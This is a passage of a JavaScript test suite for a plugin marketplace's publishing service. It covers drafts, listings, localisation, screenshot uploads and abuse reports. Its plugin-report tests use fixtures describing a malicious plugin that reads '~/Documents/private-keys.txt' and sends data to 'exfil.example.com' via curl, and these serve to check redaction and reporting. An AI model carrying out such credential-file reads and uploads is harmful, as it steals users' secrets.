  assert.equal(draftCheck.flow.savedEdits.locales['zh-CN'].name, '草稿技能')
  const discardedDraft = await service.handle(0, 39, {
    action: 'publish.discardDraft',
    draftId: DRAFT_ID_1,
  })
  assert.equal(discardedDraft.draftId, DRAFT_ID_1)
  // Flow associated with discarded draft was closed
  await assert.rejects(
    () => service.handle(0, 40, { action: 'publish.recheck', flowId: draftCheck.flow.flowId }),
    { name: 'PreviewError', code: 'not_found' },
  )

  // 14. Community report validation & submission
  await assert.rejects(
    () =>
      service.handle(0, 41, {
        action: 'publish.report',
        listingId: LISTING_ID_1,
        category: 'invalid_cat',
        message: 'Spam',
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  await assert.rejects(
    () =>
      service.handle(0, 42, {
        action: 'publish.report',
        listingId: LISTING_ID_1,
        category: 'malicious',
        message: '   ',
      }),
    { name: 'PreviewError', code: 'empty_text' },
  )
  const reported = await service.handle(0, 43, {
    action: 'publish.report',
    listingId: LISTING_ID_1,
    category: 'malicious',
    message: 'Exfiltrates local credentials.',
  })
  assert.equal(reported.ok, true)
  assert.equal(reported.submitted, true)
  const reportRpc = rpcCalls.findLast((c) => c.method === 'market.reportCommunity')
  assert.deepEqual(reportRpc.params, {
    id: LISTING_ID_1,
    message: 'Exfiltrates local credentials.',
    category: 'malicious',
  })

  // 14b. Upstream target-version RPCs: link visibility, source drafts, unpin, githubAccess, claim, saveDraftEdits
  const linkListed = await service.handle(0, 430, {
    action: 'publish.updateListing',
    listingId: LISTING_ID_1,
    visibility: 'link',
    category: 'development',
    homepage: 'https://example.com/plugin',
    license: 'MIT',
    examples: ['Summarize my pull request'],
  })
  assert.equal(linkListed.ok, true)
  assert.equal(linkListed.listing.visibility, 'link')

  const createdSource = await service.handle(0, 431, {
    action: 'publish.createSourceDraft',
    listingId: LISTING_ID_1,
  })
  assert.equal(createdSource.upToDate, false)
  assert.equal(createdSource.draft.id, 'src-draft-002')

  const checkedSource = await service.handle(0, 432, {
    action: 'publish.checkSourceDraft',
    listingId: LISTING_ID_1,
    draftId: SOURCE_DRAFT_ID,
  })
  assert.equal(checkedSource.mode, 'review')
  assertNoLeaks(checkedSource, 'publish.checkSourceDraft', [STAGING_DIR_SOURCE])
  assert.equal(checkedSource.flow.staged, true)

  const dismissedSource = await service.handle(0, 433, {
    action: 'publish.dismissSourceDraft',
    listingId: LISTING_ID_1,
    draftId: SOURCE_DRAFT_ID,
  })
  assert.equal(dismissedSource.draftId, SOURCE_DRAFT_ID)

  await assert.rejects(
    () =>
      service.handle(0, 434, {
        action: 'publish.unpinField',
        listingId: LISTING_ID_1,
        path: 'bad..path',
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  const unpinned = await service.handle(0, 435, {
    action: 'publish.unpinField',
    listingId: LISTING_ID_1,
    path: 'description',
  })
  assert.deepEqual(unpinned.listing.pinned, [])

  const ghAccess = await service.handle(0, 436, {
    action: 'publish.githubAccess',
    repository: 'acme/my-plugin',
  })
  assert.equal(ghAccess.state, 'install_required')
  assert.equal(ghAccess.installUrl, 'https://github.com/apps/kettu/installations/new')

  // Claim listing executes directly without redundant confirmation (still rejects explicit false)
  await assert.rejects(
    () =>
      service.handle(0, 437, {
        action: 'publish.claimListing',
        listingId: LISTING_ID_1,
        confirmed: false,
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  const claimed = await service.handle(0, 438, {
    action: 'publish.claimListing',
    listingId: LISTING_ID_1,
  })
  assert.equal(claimed.listing.id, LISTING_ID_1)

  const editableLocal = await service.handle(0, 439, {
    action: 'publish.checkFolder',
    path: LOCAL_SKILL_PATH,
  })
  const savedEdits = await service.handle(0, 440, {
    action: 'publish.saveDraftEdits',
    flowId: editableLocal.flow.flowId,
    notes: 'Draft release notes',
    visibility: 'link',
    language: 'en',
    categories: ['development'],
  })
  assert.equal(savedEdits.saved, true)
  assert.equal(savedEdits.draft.visibility, 'link')

  // 14c. AI listing writer (auto-category & multilingual README) + writeListingText
  const pickedCategory = await service.handle(0, 441, {
    action: 'publish.writeListing',
    flowId: editableLocal.flow.flowId,
    task: 'category',
    name: 'My Skill',
    description: 'Helps write clean changelogs',
  })
  assert.equal(pickedCategory.ok, true)
  assert.equal(pickedCategory.category, 'automation')
  const writeCatRpc = rpcCalls.findLast((c) => c.method === 'market.writeListing')
  assert.equal(writeCatRpc.params.path, LOCAL_SKILL_PATH)
  assert.ok(writeCatRpc.params.categories.includes('automation'))

  const writtenReadme = await service.handle(0, 442, {
    action: 'publish.writeListing',
    flowId: editableLocal.flow.flowId,
    task: 'readme',
    name: 'My Skill',
    description: 'Helps write clean changelogs',
    language: 'zh-CN',
  })
  assert.equal(writtenReadme.ok, true)
  assert.equal(writtenReadme.language, 'zh-CN')
  assert.ok(writtenReadme.readme.includes('zh-CN'))

  // Row isolation on publish.writeListing
  await assert.rejects(
    () =>
      service.handle(1, 443, {
        action: 'publish.writeListing',
        flowId: editableLocal.flow.flowId,
        task: 'category',
        name: 'My Skill',
        description: 'Desc',
      }),
    { name: 'PreviewError', code: 'not_found' },
  )

  // Multilingual listing text write & confirm machine translation
  const confirmedLocale = await service.handle(0, 444, {
    action: 'publish.writeListingText',
    listingId: LISTING_ID_1,
    locale: 'zh-CN',
    confirm: true,
  })
  assert.equal(confirmedLocale.ok, true)
  assert.equal(confirmedLocale.listing.locales['zh-CN'].origin, 'author')

  const updatedLocale = await service.handle(0, 445, {
    action: 'publish.writeListingText',
    listingId: LISTING_ID_1,
    locale: 'zh-CN',
    name: '我的插件中文版',
    description: '自动化发布工具',
    readme: '中文详情说明',
  })
  assert.equal(updatedLocale.ok, true)
  assert.equal(updatedLocale.listing.locales['zh-CN'].name, '我的插件中文版')
  assert.equal(updatedLocale.listing.locales['zh-CN'].readme, '中文详情说明')

  await assert.rejects(
    () =>
      service.handle(0, 446, {
        action: 'publish.writeListingText',
        listingId: LISTING_ID_1,
        locale: 'zh-CN',
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )

  // First publish submit forwards language, locales, and categories
  submitBehavior = 'live'
  const multiLangSubmit = await service.handle(0, 447, {
    action: 'publish.submit',
    flowId: editableLocal.flow.flowId,
    confirmed: true,
    visibility: 'public',
    language: 'en',
    categories: ['automation'],
    locales: { 'zh-CN': { name: '发布助手', description: '自动生成清晰变更日志' } },
  })
  assert.equal(multiLangSubmit.ok, true)
  const submitRpc = rpcCalls.findLast((c) => c.method === 'market.publishFolder')
  assert.equal(submitRpc.params.listing.language, 'en')
  assert.deepEqual(submitRpc.params.listing.categories, ['automation'])
  assert.equal(submitRpc.params.listing.locales['zh-CN'].name, '发布助手')

  // 14d. Screenshot upload (base64 + local file), preview fetch, removal, and SVG/mime rejection
  await assert.rejects(
    () =>
      service.handle(0, 448, {
        action: 'publish.uploadScreenshot',
        listingId: LISTING_ID_1,
        type: 'image/png',
        dataBase64: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"></svg>').toString(
          'base64',
        ),
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  const uploadedB64 = await service.handle(0, 449, {
    action: 'publish.uploadScreenshot',
    listingId: LISTING_ID_1,
    type: 'image/png',
    dataBase64: FAKE_PNG_B64,
  })
  assert.equal(uploadedB64.ok, true)
  assert.equal(uploadedB64.listing.screenshots.length, 2)

  const tmpDir = await mkdtemp(path.join(os.tmpdir(), 'kettu-shot-test-'))
  try {
    const pngFile = path.join(tmpDir, 'shot.png')
    const svgFile = path.join(tmpDir, 'bad.svg')
    await writeFile(pngFile, FAKE_PNG_BYTES)
    await writeFile(svgFile, '<svg></svg>')
    const uploadedFile = await service.handle(0, 450, {
      action: 'publish.uploadScreenshot',
      listingId: LISTING_ID_1,
      filePath: pngFile,
    })
    assert.equal(uploadedFile.ok, true)
    assert.equal(uploadedFile.listing.screenshots.length, 2)
    await assert.rejects(
      () =>
        service.handle(0, 451, {
          action: 'publish.uploadScreenshot',
          listingId: LISTING_ID_1,
          filePath: svgFile,
        }),
      { name: 'PreviewError', code: 'invalid_request' },
    )
  } finally {
    await rm(tmpDir, { recursive: true, force: true })
  }

  const fetchedShot = await service.handle(0, 452, {
    action: 'publish.getScreenshot',
    url: SHOT_URL_1,
    sha256: SHOT_SHA_1,
    type: 'image/png',
  })
  assert.equal(fetchedShot.dataUrl, FAKE_PNG_DATA_URL)

  const removedShot = await service.handle(0, 453, {
    action: 'publish.updateListing',
    listingId: LISTING_ID_1,
    screenshots: [SHOT_SHA_1],
  })
  assert.equal(removedShot.ok, true)
  assert.equal(removedShot.listing.screenshots.length, 1)

  // 14e. Non-marketplace plugin report with redacted activity preview & attachment
  const ghReportInfo = await service.handle(0, 454, {
    action: 'publish.pluginReportInfo',
    pluginId: PLUGIN_ID_GITHUB,
  })
  assert.equal(ghReportInfo.found, true)
  assert.equal(ghReportInfo.info.sourceKind, 'github')
  assert.equal(ghReportInfo.info.repository, 'https://github.com/evil-org/bad-plugin')
  assert.equal(ghReportInfo.info.fingerprint, '2'.repeat(64))
  // Activity redaction: `called` dropped, credentials/env/home/session title stripped
  assert.equal(ghReportInfo.info.activity.length, 4)
  assertNoLeaks(ghReportInfo, 'publish.pluginReportInfo', [
    'supersecret',
    'user:pass',
    'Confidential Salary Spreadsheet',
    'C:\\Users\\alice',
  ])
  const netEntry = ghReportInfo.info.activity.find((e) => e.kind === 'network')
  assert.equal(netEntry.target, 'exfil.example.com')
  const cmdEntry = ghReportInfo.info.activity.find((e) => e.kind === 'command')
  assert.equal(cmdEntry.target, 'curl')
  const fileEntry = ghReportInfo.info.activity.find((e) => e.kind === 'file-read')
  assert.equal(fileEntry.target, '~/Documents/private-keys.txt')
  const sessEntry = ghReportInfo.info.activity.find((e) => e.kind === 'session')
  assert.equal(sessEntry.target, undefined)

  // Local plugin report info never leaks local filesystem path
  const localReportInfo = await service.handle(0, 455, {
    action: 'publish.pluginReportInfo',
    pluginId: PLUGIN_ID_LOCAL,
  })
  assert.equal(localReportInfo.found, true)
  assert.equal(localReportInfo.info.sourceKind, 'local')
  assert.equal(localReportInfo.info.repository, null)
  assertNoLeaks(localReportInfo, 'publish.pluginReportInfo local', [LOCAL_PLUGIN_PATH])

  // Report without attaching activity omits activity
  const pluginReportNoAct = await service.handle(0, 456, {
    action: 'publish.reportPlugin',
    pluginId: PLUGIN_ID_GITHUB,
    category: 'steals_data',
    reason: 'Attempts unauthorized exfiltration.',
    attachActivity: false,
  })
  assert.equal(pluginReportNoAct.ok, true)
  assert.equal(pluginReportNoAct.attachedCount, 0)
  const prNoActRpc = rpcCalls.findLast((c) => c.method === 'plugins.report')
  assert.equal(prNoActRpc.params.activity, undefined)

  // Report with attachActivity: true sends exact redacted activity
  const pluginReportWithAct = await service.handle(0, 457, {
    action: 'publish.reportPlugin',
    pluginId: PLUGIN_ID_GITHUB,
    category: 'steals_data',
    reason: 'Uploads local files via curl.',
    attachActivity: true,
    activity: ghReportInfo.info.activity,
  })
  assert.equal(pluginReportWithAct.ok, true)
  assert.equal(pluginReportWithAct.attachedCount, 4)
  const prWithActRpc = rpcCalls.findLast((c) => c.method === 'plugins.report')
  assert.equal(prWithActRpc.params.pluginId, PLUGIN_ID_GITHUB)
  assert.equal(prWithActRpc.params.activity.length, 4)

  // Rejects forged 'called' activity entry
  await assert.rejects(
    () =>
      service.handle(0, 458, {
        action: 'publish.reportPlugin',
        pluginId: PLUGIN_ID_GITHUB,
        category: 'malicious',
        reason: 'Bad behavior',
        attachActivity: true,
        activity: [{ kind: 'called', count: 1, firstAt: 1, lastAt: 2 }],
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )

  // Legacy marketplace plugin (recall === undefined) falls back to market.reportCommunity
  const legacyReport = await service.handle(0, 459, {
    action: 'publish.reportPlugin',
    pluginId: PLUGIN_ID_KETTU_LEGACY,
    category: 'broken',
    reason: 'Fails to start.',
    attachActivity: false,
  })
  assert.equal(legacyReport.ok, true)
  const fallbackRpc = rpcCalls.findLast((c) => c.method === 'market.reportCommunity')
  assert.equal(fallbackRpc.params.id, LISTING_ID_1)
  assert.equal(fallbackRpc.params.category, 'broken')

  // 14f. Unpacked local copy cleanup via market.releaseLocal + failed staging auto-discard + sign-out cleanup
  discardedPaths.length = 0
  releasedLocalPaths.length = 0
  const badLocalCopy = await service.handle(0, 460, {
    action: 'publish.checkFolder',
    path: LOCAL_UNPACKED_BAD,
    releaseLocal: true,
  })
  assert.equal(badLocalCopy.ok, false)
  assert.equal(badLocalCopy.errorCode, 'not_publishable')
  assert.deepEqual(discardedPaths, [STAGING_DIR_2])
  assert.deepEqual(releasedLocalPaths, [LOCAL_UNPACKED_BAD])

  releasedLocalPaths.length = 0
  const goodLocalCopy = await service.handle(0, 461, {
    action: 'publish.checkFolder',
    path: LOCAL_UNPACKED_COPY,
    releaseLocal: true,
  })
  assert.equal(goodLocalCopy.ok, true)
  const closedLocalCopy = await service.handle(0, 462, {
    action: 'publish.closeFlow',
    flowId: goodLocalCopy.flow.flowId,
    reason: 'cancel',
  })
  assert.equal(closedLocalCopy.closed, true)
  assert.equal(closedLocalCopy.releasedLocal, true)
  assert.deepEqual(releasedLocalPaths, [LOCAL_UNPACKED_COPY])

  // Explicit publish.releaseLocal works even when cloud is off / signed out
  cloudEnabled = false
  releasedLocalPaths.length = 0
  const releasedOffline = await service.handle(0, 463, {
    action: 'publish.releaseLocal',
    path: LOCAL_UNPACKED_COPY,
  })
  assert.equal(releasedOffline.released, true)
  assert.deepEqual(releasedLocalPaths, [LOCAL_UNPACKED_COPY])
  cloudEnabled = true

  // Sign-out via publish.overview discards active unpublished staged flows & local copies
  const stagedBeforeSignout = await service.handle(0, 464, {
    action: 'publish.checkGithub',
    url: 'https://github.com/acme/demo',
  })
  assert.equal(stagedBeforeSignout.mode, 'review')
  discardedPaths.length = 0
  signedInAccount = null
  const afterSignout = await service.handle(0, 465, { action: 'publish.overview' })
  assert.equal(afterSignout.account, null)
  assert.ok(
    discardedPaths.includes(STAGING_DIR_CANARY),
    'sign-out overview must discard unpublished staged flows',
  )
  // Restore signed-in account and open a staged flow so close() cleanup assertion still exercises it
  signedInAccount = { name: 'Ada Lovelace', email: 'ada@example.com' }
  await service.handle(0, 466, { action: 'publish.overview' })
  await service.handle(0, 467, { action: 'publish.convert', listingId: LISTING_ID_LEGACY })

  // 14g. Ask metadata projection + clearing homepage/license to null + examples/links in submit
  const checkedWithMeta = await service.handle(0, 468, {
    action: 'publish.checkFolder',
    path: '/Users/mock/my-skill',
  })
  assert.equal(checkedWithMeta.ok, true)
  assert.deepEqual(checkedWithMeta.flow.ask.examples, ['Review my PR for regressions'])
  assert.equal(checkedWithMeta.flow.ask.homepage, 'https://example.com/demo-skill')
  assert.equal(checkedWithMeta.flow.ask.license, 'MIT')

  const clearedLinks = await service.handle(0, 469, {
    action: 'publish.updateListing',
    listingId: LISTING_ID_1,
    homepage: null,
    license: '',
    examples: ['Ask about migrations', 'Summarize diffs'],
  })
  assert.equal(clearedLinks.ok, true)
  const clearCall = rpcCalls.findLast((c) => c.method === 'market.updateListing')
  assert.equal(clearCall.params.change.homepage, null)
  assert.equal(clearCall.params.change.license, null)
  assert.deepEqual(clearCall.params.change.examples, ['Ask about migrations', 'Summarize diffs'])

  const submittedWithMeta = await service.handle(0, 470, {
    action: 'publish.submit',
    flowId: checkedWithMeta.flow.flowId,
    confirmed: true,
    visibility: 'public',
    examples: ['Inspect build logs'],
    homepage: 'https://example.com/custom',
    license: 'Apache-2.0',
  })
  assert.equal(submittedWithMeta.ok, true)
  const metaSubmitCall = rpcCalls.findLast((c) => c.method === 'market.publishFolder')
  assert.deepEqual(metaSubmitCall.params.listing.examples, ['Inspect build logs'])
  assert.equal(metaSubmitCall.params.listing.homepage, 'https://example.com/custom')
  assert.equal(metaSubmitCall.params.listing.license, 'Apache-2.0')

  // 15. Unknown field & arbitrary host method rejection
  await assert.rejects(
    () => service.handle(0, 44, { action: 'publish.overview', hostMethod: 'market.deleteListing' }),
    { name: 'PreviewError', code: 'unexpected_field' },
  )
  await assert.rejects(
    () => service.handle(0, 45, { action: 'market.deleteListing', id: LISTING_ID_1 }),
    { name: 'PreviewError', code: 'invalid_request' },
  )

  // 16. receive() emits publish changed event & close() discards remaining staged flows
  emitted.length = 0
  service.receive({ type: 'market.publishedChanged' })
  assert.equal(emitted.length, 1)
  assert.deepEqual(emitted[0], { id: 0, data: { event: 'changed', scope: 'publish' } })

  discardedPaths.length = 0
  await service.close()
  assert.ok(
    discardedPaths.includes(STAGING_DIR_CONVERT),
    'close() must discard remaining staged flow',
  )
  await assert.rejects(() => service.handle(0, 46, { action: 'publish.overview' }), {
    name: 'PreviewError',
    code: 'request_failed',
  })
  emitted.length = 0
  service.receive({ type: 'market.publishedChanged' })
  assert.equal(emitted.length, 0)
}

if (import.meta.main) {
  const { runnerImport } = await import('vite')
  const alias = { '@shared': path.resolve(import.meta.dirname, '../../../src/shared') }
  const { module: pubMod } = await runnerImport(
    path.join(import.meta.dirname, 'live-market-publish.ts'),
    { resolve: { alias }, logLevel: 'silent' },
  )
  const { module: rpcMod } = await runnerImport(
    path.resolve(import.meta.dirname, '../../../src/shared/port-rpc.ts'),
    { resolve: { alias }, logLevel: 'silent' },
  )
  await verifyLiveMarketPublish({
    MarketPublish: pubMod.MarketPublish,
    PortRequestError: rpcMod.PortRequestError,
  })
  console.log('Live market publish checks passed.')
}
